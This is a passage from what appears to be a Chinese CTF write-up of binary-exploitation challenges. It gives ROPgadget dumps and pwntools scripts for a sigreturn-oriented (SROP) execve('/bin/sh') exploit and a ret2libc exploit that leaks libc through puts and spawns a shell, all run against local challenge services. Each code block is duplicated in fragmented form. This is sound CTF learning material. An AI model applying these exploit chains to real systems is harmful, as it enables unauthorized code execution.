# 覆盖返回地址为 backdoor

p
.
sendlineafter
(
b
"Just a simple sign-in!"
,
 
payload
)

p
.
interactive
()
```

### 题目名称 Easy-syscall

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41

42

43

44

45

46

47

48

49

50

51

52

53

54

55

56

57

58

59

60

61

62
```

| ( base ) ➜ Downloads ROPgadget --binary pwn Gadgets information ============================================================ 0x00000000004010eb : add bh, bh ; loopne 0x401155 ; nop ; ret 0x00000000004010bc : add byte ptr [ rax ] , al ; add byte ptr [ rax ] , al ; endbr64 ; ret 0x0000000000401221 : add byte ptr [ rax ] , al ; add byte ptr [ rax ] , al ; pop rbp ; ret 0x0000000000401036 : add byte ptr [ rax ] , al ; add dl, dh ; jmp 0x401020 0x000000000040115a : add byte ptr [ rax ] , al ; add dword ptr [ rbp - 0x3d ] , ebx ; nop ; ret 0x00000000004010be : add byte ptr [ rax ] , al ; endbr64 ; ret 0x0000000000401223 : add byte ptr [ rax ] , al ; pop rbp ; ret 0x0000000000401183 : add byte ptr [ rax ] , al ; syscall 0x000000000040100d : add byte ptr [ rax ] , al ; test rax, rax ; je 0x401016 ; call rax 0x000000000040115b : add byte ptr [ rcx ] , al ; pop rbp ; ret 0x0000000000401159 : add byte ptr cs: [ rax ] , al ; add dword ptr [ rbp - 0x3d ] , ebx ; nop ; ret 0x00000000004010ea : add dil, dil ; loopne 0x401155 ; nop ; ret 0x0000000000401038 : add dl, dh ; jmp 0x401020 0x000000000040115c : add dword ptr [ rbp - 0x3d ] , ebx ; nop ; ret 0x0000000000401157 : add eax, 0x2efb ; add dword ptr [ rbp - 0x3d ] , ebx ; nop ; ret 0x0000000000401017 : add esp, 8 ; ret 0x0000000000401016 : add rsp, 8 ; ret 0x00000000004011bf : call qword ptr [ rax + 0xff3c3c9 ] 0x000000000040103e : call qword ptr [ rax - 0x5e1f00d ] 0x0000000000401014 : call rax 0x0000000000401173 : cli ; jmp 0x401100 0x00000000004010c3 : cli ; ret 0x000000000040122b : cli ; sub rsp, 8 ; add rsp, 8 ; ret 0x0000000000401170 : endbr64 ; jmp 0x401100 0x00000000004010c0 : endbr64 ; ret 0x000000000040117d : in eax, 0x48 ; mov eax, 0xf ; syscall 0x0000000000401012 : je 0x401016 ; call rax 0x00000000004010e5 : je 0x4010f0 ; mov edi, 0x404040 ; jmp rax 0x0000000000401127 : je 0x401130 ; mov edi, 0x404040 ; jmp rax 0x000000000040103a : jmp 0x401020 0x0000000000401174 : jmp 0x401100 0x000000000040100b : jmp 0x4840103f 0x00000000004010ec : jmp rax 0x00000000004011c1 : leave ; ret 0x00000000004010ed : loopne 0x401155 ; nop ; ret 0x0000000000401156 : mov byte ptr [ rip + 0x2efb ] , 1 ; pop rbp ; ret 0x0000000000401220 : mov eax, 0 ; pop rbp ; ret 0x000000000040117f : mov eax, 0xf ; syscall 0x000000000040117c : mov ebp, esp ; mov rax, 0xf ; syscall 0x00000000004010e7 : mov edi, 0x404040 ; jmp rax 0x000000000040117e : mov rax, 0xf ; syscall 0x00000000004011c0 : nop ; leave ; ret 0x0000000000401187 : nop ; pop rbp ; ret 0x00000000004010ef : nop ; ret 0x000000000040116c : nop dword ptr [ rax ] ; endbr64 ; jmp 0x401100 0x00000000004010e6 : or dword ptr [ rdi + 0x404040 ] , edi ; jmp rax 0x000000000040115d : pop rbp ; ret 0x000000000040101a : ret 0x0000000000401180 : ror byte ptr [ rdi ] , 0 ; add byte ptr [ rax ] , al ; syscall 0x0000000000401011 : sal byte ptr [ rdx + rax - 1 ] , 0xd0 ; add rsp, 8 ; ret 0x000000000040105b : sar edi, 0xff ; call qword ptr [ rax - 0x5e1f00d ] 0x0000000000401158 : sti ; add byte ptr cs: [ rax ] , al ; add dword ptr [ rbp - 0x3d ] , ebx ; nop ; ret 0x000000000040122d : sub esp, 8 ; add rsp, 8 ; ret 0x000000000040122c : sub rsp, 8 ; add rsp, 8 ; ret 0x0000000000401185 : syscall 0x0000000000401010 : test eax, eax ; je 0x401016 ; call rax 0x00000000004010e3 : test eax, eax ; je 0x4010f0 ; mov edi, 0x404040 ; jmp rax 0x0000000000401125 : test eax, eax ; je 0x401130 ; mov edi, 0x404040 ; jmp rax 0x000000000040100f : test rax, rax ; je 0x401016 ; call rax |

```
(
base
)
 ➜ Downloads ROPgadget --binary pwn

Gadgets 
information

============================================================

0x00000000004010eb : add bh, bh 
;
 loopne 0x401155 
;
 nop 
;
 ret

0x00000000004010bc : add byte ptr 
[
rax
]
, al 
;
 add byte ptr 
[
rax
]
, al 
;
 endbr64 
;
 ret

0x0000000000401221 : add byte ptr 
[
rax
]
, al 
;
 add byte ptr 
[
rax
]
, al 
;
 pop rbp 
;
 ret

0x0000000000401036 : add byte ptr 
[
rax
]
, al 
;
 add dl, dh 
;
 jmp 0x401020

0x000000000040115a : add byte ptr 
[
rax
]
, al 
;
 add dword ptr 
[
rbp - 0x3d
]
, ebx 
;
 nop 
;
 ret

0x00000000004010be : add byte ptr 
[
rax
]
, al 
;
 endbr64 
;
 ret

0x0000000000401223 : add byte ptr 
[
rax
]
, al 
;
 pop rbp 
;
 ret

0x0000000000401183 : add byte ptr 
[
rax
]
, al 
;
 syscall

0x000000000040100d : add byte ptr 
[
rax
]
, al 
;
 
test
 rax, rax 
;
 je 0x401016 
;
 call rax

0x000000000040115b : add byte ptr 
[
rcx
]
, al 
;
 pop rbp 
;
 ret

0x0000000000401159 : add byte ptr cs:
[
rax
]
, al 
;
 add dword ptr 
[
rbp - 0x3d
]
, ebx 
;
 nop 
;
 ret

0x00000000004010ea : add dil, dil 
;
 loopne 0x401155 
;
 nop 
;
 ret

0x0000000000401038 : add dl, dh 
;
 jmp 0x401020

0x000000000040115c : add dword ptr 
[
rbp - 0x3d
]
, ebx 
;
 nop 
;
 ret

0x0000000000401157 : add eax, 0x2efb 
;
 add dword ptr 
[
rbp - 0x3d
]
, ebx 
;
 nop 
;
 ret

0x0000000000401017 : add esp, 
8
 
;
 ret

0x0000000000401016 : add rsp, 
8
 
;
 ret

0x00000000004011bf : call qword ptr 
[
rax + 0xff3c3c9
]

0x000000000040103e : call qword ptr 
[
rax - 0x5e1f00d
]

0x0000000000401014 : call rax

0x0000000000401173 : cli 
;
 jmp 0x401100

0x00000000004010c3 : cli 
;
 ret

0x000000000040122b : cli 
;
 sub rsp, 
8
 
;
 add rsp, 
8
 
;
 ret

0x0000000000401170 : endbr64 
;
 jmp 0x401100

0x00000000004010c0 : endbr64 
;
 ret

0x000000000040117d : in eax, 0x48 
;
 mov eax, 0xf 
;
 syscall

0x0000000000401012 : je 0x401016 
;
 call rax

0x00000000004010e5 : je 0x4010f0 
;
 mov edi, 0x404040 
;
 jmp rax

0x0000000000401127 : je 0x401130 
;
 mov edi, 0x404040 
;
 jmp rax

0x000000000040103a : jmp 0x401020

0x0000000000401174 : jmp 0x401100

0x000000000040100b : jmp 0x4840103f

0x00000000004010ec : jmp rax

0x00000000004011c1 : leave 
;
 ret

0x00000000004010ed : loopne 0x401155 
;
 nop 
;
 ret

0x0000000000401156 : mov byte ptr 
[
rip + 0x2efb
]
, 
1
 
;
 pop rbp 
;
 ret

0x0000000000401220 : mov eax, 
0
 
;
 pop rbp 
;
 ret

0x000000000040117f : mov eax, 0xf 
;
 syscall

0x000000000040117c : mov ebp, esp 
;
 mov rax, 0xf 
;
 syscall

0x00000000004010e7 : mov edi, 0x404040 
;
 jmp rax

0x000000000040117e : mov rax, 0xf 
;
 syscall

0x00000000004011c0 : nop 
;
 leave 
;
 ret

0x0000000000401187 : nop 
;
 pop rbp 
;
 ret

0x00000000004010ef : nop 
;
 ret

0x000000000040116c : nop dword ptr 
[
rax
]
 
;
 endbr64 
;
 jmp 0x401100

0x00000000004010e6 : or dword ptr 
[
rdi + 0x404040
]
, edi 
;
 jmp rax

0x000000000040115d : pop rbp 
;
 ret

0x000000000040101a : ret

0x0000000000401180 : ror byte ptr 
[
rdi
]
, 
0
 
;
 add byte ptr 
[
rax
]
, al 
;
 syscall

0x0000000000401011 : sal byte ptr 
[
rdx + rax - 1
]
, 0xd0 
;
 add rsp, 
8
 
;
 ret

0x000000000040105b : sar edi, 0xff 
;
 call qword ptr 
[
rax - 0x5e1f00d
]

0x0000000000401158 : sti 
;
 add byte ptr cs:
[
rax
]
, al 
;
 add dword ptr 
[
rbp - 0x3d
]
, ebx 
;
 nop 
;
 ret

0x000000000040122d : sub esp, 
8
 
;
 add rsp, 
8
 
;
 ret

0x000000000040122c : sub rsp, 
8
 
;
 add rsp, 
8
 
;
 ret

0x0000000000401185 : syscall

0x0000000000401010 : 
test
 eax, eax 
;
 je 0x401016 
;
 call rax

0x00000000004010e3 : 
test
 eax, eax 
;
 je 0x4010f0 
;
 mov edi, 0x404040 
;
 jmp rax

0x0000000000401125 : 
test
 eax, eax 
;
 je 0x401130 
;
 mov edi, 0x404040 
;
 jmp rax

0x000000000040100f : 
test
 rax, rax 
;
 je 0x401016 
;
 call rax
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32
```

| from pwn import * context . arch = 'amd64' context . log_level = 'info' p = remote ( "127.0.0.1" , 61027 ) # 找到的 gadget 地址 syscall = 0x401185 binsh_addr = 0x402008 pop_rbp = 0x40115d ret = 0x40101a # 构造 SROP payload frame = SigreturnFrame () frame . rax = 59 # execve 系统调用号 frame . rdi = binsh_addr # "/bin/sh" 字符串地址 frame . rsi = 0 # argv = NULL frame . rdx = 0 # envp = NULL frame . rip = syscall # 执行 syscall payload = b 'A' * ( 48 + 8 ) # 填充缓冲区 + rbp # 首先设置 rax = 0xf (sigreturn 系统调用号) # 我们需要找到一个设置 rax 的方法 # 观察发现 0x40117f : mov eax, 0xf ; syscall mov_eax_0xf = 0x40117f payload += p64 ( mov_eax_0xf ) # 设置 rax=0xf 并执行 syscall payload += bytes ( frame ) # sigreturn frame p . sendlineafter ( b "It seems that something is hidden here..." , payload ) p . interactive () |

```
from
 
pwn
 
import
 
*

context
.
arch
 
=
 
'amd64'

context
.
log_level
 
=
 
'info'

p
 
=
 
remote
(
"127.0.0.1"
,
61027
)

# 找到的 gadget 地址

syscall
 
=
 
0x401185

binsh_addr
 
=
 
0x402008

pop_rbp
 
=
 
0x40115d

ret
 
=
 
0x40101a

# 构造 SROP payload

frame
 
=
 
SigreturnFrame
()

frame
.
rax
 
=
 
59
 
# execve 系统调用号

frame
.
rdi
 
=
 
binsh_addr
 
# "/bin/sh" 字符串地址

frame
.
rsi
 
=
 
0
 
# argv = NULL

frame
.
rdx
 
=
 
0
 
# envp = NULL

frame
.
rip
 
=
 
syscall
 
# 执行 syscall

payload
 
=
 
b
'A'
 
*
 
(
48
 
+
 
8
)
 
# 填充缓冲区 + rbp

# 首先设置 rax = 0xf (sigreturn 系统调用号)

# 我们需要找到一个设置 rax 的方法

# 观察发现 0x40117f : mov eax, 0xf ; syscall

mov_eax_0xf
 
=
 
0x40117f

payload
 
+=
 
p64
(
mov_eax_0xf
)
 
# 设置 rax=0xf 并执行 syscall

payload
 
+=
 
bytes
(
frame
)
 
# sigreturn frame

p
.
sendlineafter
(
b
"It seems that something is hidden here..."
,
 
payload
)

p
.
interactive
()
```

### 题目名称 pop（三血）

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 42 43 44 45 46 47 48 49 50 51 52 53 54 55 56 57 58 59 60 61 62 63 64 65 66 67 68 69 70 71 72 73 74 75 76 77 78 79 80 81 82 83 84 85 86 87 88 89 90 91 92 93 94 95 96 97 98 99 100 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

 10

 11

 12

 13

 14

 15

 16

 17

 18

 19

 20

 21

 22

 23

 24

 25

 26

 27

 28

 29

 30

 31

 32

 33

 34

 35

 36

 37

 38

 39

 40

 41

 42

 43

 44

 45

 46

 47

 48

 49

 50

 51

 52

 53

 54

 55

 56

 57

 58

 59

 60

 61

 62

 63

 64

 65

 66

 67

 68

 69

 70

 71

 72

 73

 74

 75

 76

 77

 78

 79

 80

 81

 82

 83

 84

 85

 86

 87

 88

 89

 90

 91

 92

 93

 94

 95

 96

 97

 98

 99

100
```

| (base) ➜ attachment ROPgadget --binary pwn Gadgets information ============================================================ 0x0000000000400582 : adc byte ptr [rax], ah ; jmp rax 0x0000000000400581 : adc byte ptr [rax], spl ; jmp rax 0x000000000040057e : adc dword ptr [rbp - 0x41], ebx ; adc byte ptr [rax], spl ; jmp rax 0x0000000000400507 : add al, byte ptr [rax] ; add byte ptr [rax], al ; jmp 0x4004d0 0x000000000040071f : add bl, dh ; ret 0x000000000040071d : add byte ptr [rax], al ; add bl, dh ; ret 0x000000000040071b : add byte ptr [rax], al ; add byte ptr [rax], al ; add bl, dh ; ret 0x00000000004004e7 : add byte ptr [rax], al ; add byte ptr [rax], al ; jmp 0x4004d0 0x000000000040058c : add byte ptr [rax], al ; add byte ptr [rax], al ; pop rbp ; ret 0x000000000040071c : add byte ptr [rax], al ; add byte ptr [rax], al ; repz ret 0x00000000004004c3 : add byte ptr [rax], al ; add rsp, 8 ; ret 0x00000000004004e9 : add byte ptr [rax], al ; jmp 0x4004d0 0x000000000040058e : add byte ptr [rax], al ; pop rbp ; ret 0x000000000040071e : add byte ptr [rax], al ; repz ret 0x0000000000400608 : add byte ptr [rbp + 5], dh ; jmp 0x4005a0 0x00000000004005f8 : add byte ptr [rcx], al ; repz ret 0x0000000000400700 : add dword ptr [rax + 0x39], ecx ; jmp 0x40077a 0x00000000004004f7 : add dword ptr [rax], eax ; add byte ptr [rax], al ; jmp 0x4004d0 0x00000000004005f4 : add eax, 0x200a6e ; add ebx, esi ; ret 0x0000000000400517 : add eax, dword ptr [rax] ; add byte ptr [rax], al ; jmp 0x4004d0 0x00000000004006db : add ebp, eax ; iretd 0x00000000004005f9 : add ebx, esi ; ret 0x00000000004004c6 : add esp, 8 ; ret 0x00000000004004c5 : add rsp, 8 ; ret 0x00000000004005f7 : and byte ptr [rax], al ; add ebx, esi ; ret 0x00000000004004e4 : and byte ptr [rax], al ; push 0 ; jmp 0x4004d0 0x00000000004004f4 : and byte ptr [rax], al ; push 1 ; jmp 0x4004d0 0x0000000000400504 : and byte ptr [rax], al ; push 2 ; jmp 0x4004d0 0x0000000000400514 : and byte ptr [rax], al ; push 3 ; jmp 0x4004d0 0x0000000000400502 : and cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 2 ; jmp 0x4004d0 0x0000000000400648 : call qword ptr [rax + 0x4855c3c9] 0x0000000000400803 : call qword ptr [rax] 0x0000000000400625 : call qword ptr [rbp + 0x48] 0x000000000040061e : call rax 0x0000000000400606 : cmp dword ptr [rdi], 0 ; jne 0x400610 ; jmp 0x4005a0 0x0000000000400605 : cmp qword ptr [rdi], 0 ; jne 0x400610 ; jmp 0x4005a0 0x00000000004006fc : fmul qword ptr [rax - 0x7d] ; ret 0x00000000004006d6 : in al, dx ; or byte ptr [rax - 0x3f], cl ; std ; add ebp, eax ; iretd 0x0000000000400619 : int1 ; push rbp ; mov rbp, rsp ; call rax 0x00000000004006dd : iretd 0x000000000040057d : je 0x400590 ; pop rbp ; mov edi, 0x601048 ; jmp rax 0x00000000004005cb : je 0x4005d8 ; pop rbp ; mov edi, 0x601048 ; jmp rax 0x0000000000400618 : je 0x40060b ; push rbp ; mov rbp, rsp ; call rax 0x00000000004004eb : jmp 0x4004d0 0x000000000040060b : jmp 0x4005a0 0x0000000000400703 : jmp 0x40077a 0x000000000040086b : jmp qword ptr [rbp] 0x000000000040082b : jmp qword ptr [rsi] 0x0000000000400585 : jmp rax 0x0000000000400609 : jne 0x400610 ; jmp 0x4005a0 0x000000000040064a : leave ; ret 0x00000000004005f3 : mov byte ptr [rip + 0x200a6e], 1 ; repz ret 0x00000000004006a0 : mov eax, 0 ; pop rbp ; ret 0x000000000040061c : mov ebp, esp ; call rax 0x0000000000400580 : mov edi, 0x601048 ; jmp rax 0x000000000040061b : mov rbp, rsp ; call rax 0x0000000000400649 : nop ; leave ; ret 0x0000000000400588 : nop dword ptr [rax + rax] ; pop rbp ; ret 0x0000000000400718 : nop dword ptr [rax + rax] ; repz ret 0x00000000004005d5 : nop dword ptr [rax] ; pop rbp ; ret 0x00000000004005f6 : or ah, byte ptr [rax] ; add byte ptr [rcx], al ; repz ret 0x00000000004006d7 : or byte ptr [rax - 0x3f], cl ; std ; add ebp, eax ; iretd 0x00000000004005cc : or ebx, dword ptr [rbp - 0x41] ; adc byte ptr [rax], spl ; jmp rax 0x00000000004005f5 : outsb dx, byte ptr [rsi] ; or ah, byte ptr [rax] ; add byte ptr [rcx], al ; repz ret 0x000000000040070c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret 0x000000000040070e : pop r13 ; pop r14 ; pop r15 ; ret 0x0000000000400710 : pop r14 ; pop r15 ; ret 0x0000000000400712 : pop r15 ; ret 0x0000000000400620 : pop rbp ; jmp 0x4005a0 0x00000000004005f2 : pop rbp ; mov byte ptr [rip + 0x200a6e], 1 ; repz ret 0x000000000040057f : pop rbp ; mov edi, 0x601048 ; jmp rax 0x000000000040070b : pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret 0x000000000040070f : pop rbp ; pop r14 ; pop r15 ; ret 0x0000000000400590 : pop rbp ; ret 0x0000000000400713 : pop rdi ; ret 0x0000000000400711 : pop rsi ; pop r15 ; ret 0x000000000040070d : pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret 0x00000000004004e6 : push 0 ; jmp 0x4004d0 0x00000000004004f6 : push 1 ; jmp 0x4004d0 0x0000000000400506 : push 2 ; jmp 0x4004d0 0x0000000000400516 : push 3 ; jmp 0x4004d0 0x000000000040061a : push rbp ; mov rbp, rsp ; call rax 0x00000000004005fa : repz ret 0x00000000004004c9 : ret 0x00000000004005ca : sal byte ptr [rbx + rcx + 0x5d], 0xbf ; adc byte ptr [rax], spl ; jmp rax 0x000000000040057c : sal byte ptr [rcx + rdx + 0x5d], 0xbf ; adc byte ptr [rax], spl ; jmp rax 0x0000000000400617 : sal byte ptr [rcx + rsi*8 + 0x55], 0x48 ; mov ebp, esp ; call rax 0x0000000000400512 : sbb cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 3 ; jmp 0x4004d0 0x00000000004006da : std ; add ebp, eax ; iretd 0x00000000004004f2 : sub cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 1 ; jmp 0x4004d0 0x0000000000400725 : sub esp, 8 ; add rsp, 8 ; ret 0x0000000000400724 : sub rsp, 8 ; add rsp, 8 ; ret 0x000000000040058a : test byte ptr [rax], al ; add byte ptr [rax], al ; add byte ptr [rax], al ; pop rbp ; ret 0x000000000040071a : test byte ptr [rax], al ; add byte ptr [rax], al ; add byte ptr [rax], al ; repz ret 0x0000000000400616 : test eax, eax ; je 0x40060b ; push rbp ; mov rbp, rsp ; call rax 0x0000000000400615 : test rax, rax ; je 0x40060b ; push rbp ; mov rbp, rsp ; call rax 0x00000000004004e2 : xor cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 0 ; jmp 0x4004d0 |

```
(base) ➜ attachment ROPgadget --binary pwn

Gadgets information

============================================================

0x0000000000400582 : adc byte ptr [rax], ah ; jmp rax

0x0000000000400581 : adc byte ptr [rax], spl ; jmp rax

0x000000000040057e : adc dword ptr [rbp - 0x41], ebx ; adc byte ptr [rax], spl ; jmp rax

0x0000000000400507 : add al, byte ptr [rax] ; add byte ptr [rax], al ; jmp 0x4004d0

0x000000000040071f : add bl, dh ; ret

0x000000000040071d : add byte ptr [rax], al ; add bl, dh ; ret

0x000000000040071b : add byte ptr [rax], al ; add byte ptr [rax], al ; add bl, dh ; ret

0x00000000004004e7 : add byte ptr [rax], al ; add byte ptr [rax], al ; jmp 0x4004d0

0x000000000040058c : add byte ptr [rax], al ; add byte ptr [rax], al ; pop rbp ; ret

0x000000000040071c : add byte ptr [rax], al ; add byte ptr [rax], al ; repz ret

0x00000000004004c3 : add byte ptr [rax], al ; add rsp, 8 ; ret

0x00000000004004e9 : add byte ptr [rax], al ; jmp 0x4004d0

0x000000000040058e : add byte ptr [rax], al ; pop rbp ; ret

0x000000000040071e : add byte ptr [rax], al ; repz ret

0x0000000000400608 : add byte ptr [rbp + 5], dh ; jmp 0x4005a0

0x00000000004005f8 : add byte ptr [rcx], al ; repz ret

0x0000000000400700 : add dword ptr [rax + 0x39], ecx ; jmp 0x40077a

0x00000000004004f7 : add dword ptr [rax], eax ; add byte ptr [rax], al ; jmp 0x4004d0

0x00000000004005f4 : add eax, 0x200a6e ; add ebx, esi ; ret

0x0000000000400517 : add eax, dword ptr [rax] ; add byte ptr [rax], al ; jmp 0x4004d0

0x00000000004006db : add ebp, eax ; iretd

0x00000000004005f9 : add ebx, esi ; ret

0x00000000004004c6 : add esp, 8 ; ret

0x00000000004004c5 : add rsp, 8 ; ret

0x00000000004005f7 : and byte ptr [rax], al ; add ebx, esi ; ret

0x00000000004004e4 : and byte ptr [rax], al ; push 0 ; jmp 0x4004d0

0x00000000004004f4 : and byte ptr [rax], al ; push 1 ; jmp 0x4004d0

0x0000000000400504 : and byte ptr [rax], al ; push 2 ; jmp 0x4004d0

0x0000000000400514 : and byte ptr [rax], al ; push 3 ; jmp 0x4004d0

0x0000000000400502 : and cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 2 ; jmp 0x4004d0

0x0000000000400648 : call qword ptr [rax + 0x4855c3c9]

0x0000000000400803 : call qword ptr [rax]

0x0000000000400625 : call qword ptr [rbp + 0x48]

0x000000000040061e : call rax

0x0000000000400606 : cmp dword ptr [rdi], 0 ; jne 0x400610 ; jmp 0x4005a0

0x0000000000400605 : cmp qword ptr [rdi], 0 ; jne 0x400610 ; jmp 0x4005a0

0x00000000004006fc : fmul qword ptr [rax - 0x7d] ; ret

0x00000000004006d6 : in al, dx ; or byte ptr [rax - 0x3f], cl ; std ; add ebp, eax ; iretd

0x0000000000400619 : int1 ; push rbp ; mov rbp, rsp ; call rax

0x00000000004006dd : iretd

0x000000000040057d : je 0x400590 ; pop rbp ; mov edi, 0x601048 ; jmp rax

0x00000000004005cb : je 0x4005d8 ; pop rbp ; mov edi, 0x601048 ; jmp rax

0x0000000000400618 : je 0x40060b ; push rbp ; mov rbp, rsp ; call rax

0x00000000004004eb : jmp 0x4004d0

0x000000000040060b : jmp 0x4005a0

0x0000000000400703 : jmp 0x40077a

0x000000000040086b : jmp qword ptr [rbp]

0x000000000040082b : jmp qword ptr [rsi]

0x0000000000400585 : jmp rax

0x0000000000400609 : jne 0x400610 ; jmp 0x4005a0

0x000000000040064a : leave ; ret

0x00000000004005f3 : mov byte ptr [rip + 0x200a6e], 1 ; repz ret

0x00000000004006a0 : mov eax, 0 ; pop rbp ; ret

0x000000000040061c : mov ebp, esp ; call rax

0x0000000000400580 : mov edi, 0x601048 ; jmp rax

0x000000000040061b : mov rbp, rsp ; call rax

0x0000000000400649 : nop ; leave ; ret

0x0000000000400588 : nop dword ptr [rax + rax] ; pop rbp ; ret

0x0000000000400718 : nop dword ptr [rax + rax] ; repz ret

0x00000000004005d5 : nop dword ptr [rax] ; pop rbp ; ret

0x00000000004005f6 : or ah, byte ptr [rax] ; add byte ptr [rcx], al ; repz ret

0x00000000004006d7 : or byte ptr [rax - 0x3f], cl ; std ; add ebp, eax ; iretd

0x00000000004005cc : or ebx, dword ptr [rbp - 0x41] ; adc byte ptr [rax], spl ; jmp rax

0x00000000004005f5 : outsb dx, byte ptr [rsi] ; or ah, byte ptr [rax] ; add byte ptr [rcx], al ; repz ret

0x000000000040070c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret

0x000000000040070e : pop r13 ; pop r14 ; pop r15 ; ret

0x0000000000400710 : pop r14 ; pop r15 ; ret

0x0000000000400712 : pop r15 ; ret

0x0000000000400620 : pop rbp ; jmp 0x4005a0

0x00000000004005f2 : pop rbp ; mov byte ptr [rip + 0x200a6e], 1 ; repz ret

0x000000000040057f : pop rbp ; mov edi, 0x601048 ; jmp rax

0x000000000040070b : pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret

0x000000000040070f : pop rbp ; pop r14 ; pop r15 ; ret

0x0000000000400590 : pop rbp ; ret

0x0000000000400713 : pop rdi ; ret

0x0000000000400711 : pop rsi ; pop r15 ; ret

0x000000000040070d : pop rsp ; pop r13 ; pop r14 ; pop r15 ; ret

0x00000000004004e6 : push 0 ; jmp 0x4004d0

0x00000000004004f6 : push 1 ; jmp 0x4004d0

0x0000000000400506 : push 2 ; jmp 0x4004d0

0x0000000000400516 : push 3 ; jmp 0x4004d0

0x000000000040061a : push rbp ; mov rbp, rsp ; call rax

0x00000000004005fa : repz ret

0x00000000004004c9 : ret

0x00000000004005ca : sal byte ptr [rbx + rcx + 0x5d], 0xbf ; adc byte ptr [rax], spl ; jmp rax

0x000000000040057c : sal byte ptr [rcx + rdx + 0x5d], 0xbf ; adc byte ptr [rax], spl ; jmp rax

0x0000000000400617 : sal byte ptr [rcx + rsi*8 + 0x55], 0x48 ; mov ebp, esp ; call rax

0x0000000000400512 : sbb cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 3 ; jmp 0x4004d0

0x00000000004006da : std ; add ebp, eax ; iretd

0x00000000004004f2 : sub cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 1 ; jmp 0x4004d0

0x0000000000400725 : sub esp, 8 ; add rsp, 8 ; ret

0x0000000000400724 : sub rsp, 8 ; add rsp, 8 ; ret

0x000000000040058a : test byte ptr [rax], al ; add byte ptr [rax], al ; add byte ptr [rax], al ; pop rbp ; ret

0x000000000040071a : test byte ptr [rax], al ; add byte ptr [rax], al ; add byte ptr [rax], al ; repz ret

0x0000000000400616 : test eax, eax ; je 0x40060b ; push rbp ; mov rbp, rsp ; call rax

0x0000000000400615 : test rax, rax ; je 0x40060b ; push rbp ; mov rbp, rsp ; call rax

0x00000000004004e2 : xor cl, byte ptr [rbx] ; and byte ptr [rax], al ; push 0 ; jmp 0x4004d0
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 37 38 39 40 41 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36

37

38

39

40

41
```

| from pwn import * context . arch = 'amd64' context . log_level = 'info' # p = process('./pwn') p = remote ( "127.0.0.1" , 61839 ) elf = ELF ( './pwn' ) libc = ELF ( './libc-2.23.so' ) pop_rdi = 0x0400713 ret = 0x04004c9 puts_plt = 0x04004E0 vuln_addr = 0x0400626 # 泄露 libc offset = 16 + 8 payload1 = b 'A' * offset payload1 += p64 ( pop_rdi ) payload1 += p64 ( elf . got [ 'puts' ]) payload1 += p64 ( puts_plt ) payload1 += p64 ( vuln_addr ) p . sendlineafter ( b "No backdoors this time!" , payload1 ) p . recvline () leak = u64 ( p . recv ( 6 ) . ljust ( 8 , b ' \x00 ' )) # 计算地址 libc_base = leak - libc . symbols [ 'puts' ] system = libc_base + libc . symbols [ 'system' ] binsh = libc_base + next ( libc . search ( b '/bin/sh' )) # 获取 shell payload2 = b 'A' * offset payload2 += p64 ( ret ) # 栈对齐 payload2 += p64 ( pop_rdi ) payload2 += p64 ( binsh ) payload2 += p64 ( system ) p . sendlineafter ( b "No backdoors this time!" , payload2 ) p . interactive () |

```
from
 
pwn
 
import
 
*

context
.
arch
 
=
 
'amd64'

context
.
log_level
 
=
 
'info'

# p = process('./pwn')

p
 
=
 
remote
(
"127.0.0.1"
,
61839
)

elf
 
=
 
ELF
(
'./pwn'
)
 

libc
 
=
 
ELF
(
'./libc-2.23.so'
)

pop_rdi
 
=
 
0x0400713

ret
 
=
 
0x04004c9

puts_plt
 
=
 
0x04004E0

vuln_addr
 
=
 
0x0400626

# 泄露 libc

offset
 
=
 
16
 
+
 
8

payload1
 
=
 
b
'A'
 
*
 
offset

payload1
 
+=
 
p64
(
pop_rdi
)

payload1
 
+=
 
p64
(
elf
.
got
[
'puts'
])

payload1
 
+=
 
p64
(
puts_plt
)

payload1
 
+=
 
p64
(
vuln_addr
)

p
.
sendlineafter
(
b
"No backdoors this time!"
,
 
payload1
)

p
.
recvline
()

leak
 
=
 
u64
(
p
.
recv
(
6
)
.
ljust
(
8
,
 
b
'
\x00
'
))

# 计算地址

libc_base
 
=
 
leak
 
-
 
libc
.
symbols
[
'puts'
]

system
 
=
 
libc_base
 
+
 
libc
.
symbols
[
'system'
]

binsh
 
=
 
libc_base
 
+
 
next
(
libc
.
search
(
b
'/bin/sh'
))

# 获取 shell

payload2
 
=
 
b
'A'
 
*
 
offset

payload2
 
+=
 
p64
(
ret
)
 
# 栈对齐

payload2
 
+=
 
p64
(
pop_rdi
)

payload2
 
+=
 
p64
(
binsh
)

payload2
 
+=
 
p64
(
system
)

p
.
sendlineafter
(
b
"No backdoors this time!"
,
 
payload2
)

p
.
interactive
()
```

## Reverse

### 题目名称 Singin

